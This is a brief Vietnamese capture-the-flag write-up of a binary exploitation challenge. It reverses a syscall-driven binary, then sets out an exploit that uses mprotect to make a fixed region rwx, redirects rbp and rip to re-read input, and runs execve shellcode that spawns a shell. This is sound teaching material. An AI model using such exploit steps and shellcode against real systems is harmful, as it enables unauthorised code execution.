### 1 REVERSE 

<img width="351" height="289" alt="Screenshot from 2026-12-20 23-18-02" src="https://github.com/user-attachments/assets/d47de102-aaba-400d-9ef5-3eaa0b8fa8ae" />

Ta thấy hàm sys_read cho phép nhập vào 0x200 bytes

Tiếp đến là debug đông ,ta thấy đươc :

<img width="667" height="556" alt="image" src="https://github.com/user-attachments/assets/6d29109f-897b-4183-9d6e-4608eea0f2ce" />

Tại vị trí start + 0x46 cho phép lấy dữ liệu lần lượt tai  các vị trí trong buffer để truyền vào rdi,rsi,rdx,ax(DWORD của rax):

    0x40102e <_start+46>:	mov    rdi,QWORD PTR [rbp-0x13]
    0x401032 <_start+50>:	mov    rsi,QWORD PTR [rbp-0x37]
    0x401036 <_start+54>:	mov    rdx,QWORD PTR [rbp-0x83]
    0x40103d <_start+61>:	mov    ax,WORD PTR [rbp-0xcc]

Sau đó chương trình sẽ chạy syscall (nếu như rax không phải là 0x3b)
### 2 IDEA

Bước 1: mprotect cho một địa chỉ không bị ảnh hưởng bới ASLR
mprotect(0x400000,0x100,7) -->  0x0000000000400000 0x0000000000401000 0x0000000000000000 rwx

đồng thời overwrite rbp -> 0x400b00 , rip -> 0x40010b để chạy lại sys_read
Bước 2:  lap lai va ghi de len rw_section

<img width="508" height="116" alt="image" src="https://github.com/user-attachments/assets/0aa647b9-6c7f-40ef-bd29-d37e000326c1" />

Hiện tại rbp đang = 0x400b00 nên ta sẽ nhập shellcode vao địa chỉ 0x400a00

asm
'''

    mov rdi,0x0000000000400a40
    mov rax, 0x3b
    xor rdx,rdx
    xor rsi,rsi
    syscall
'''
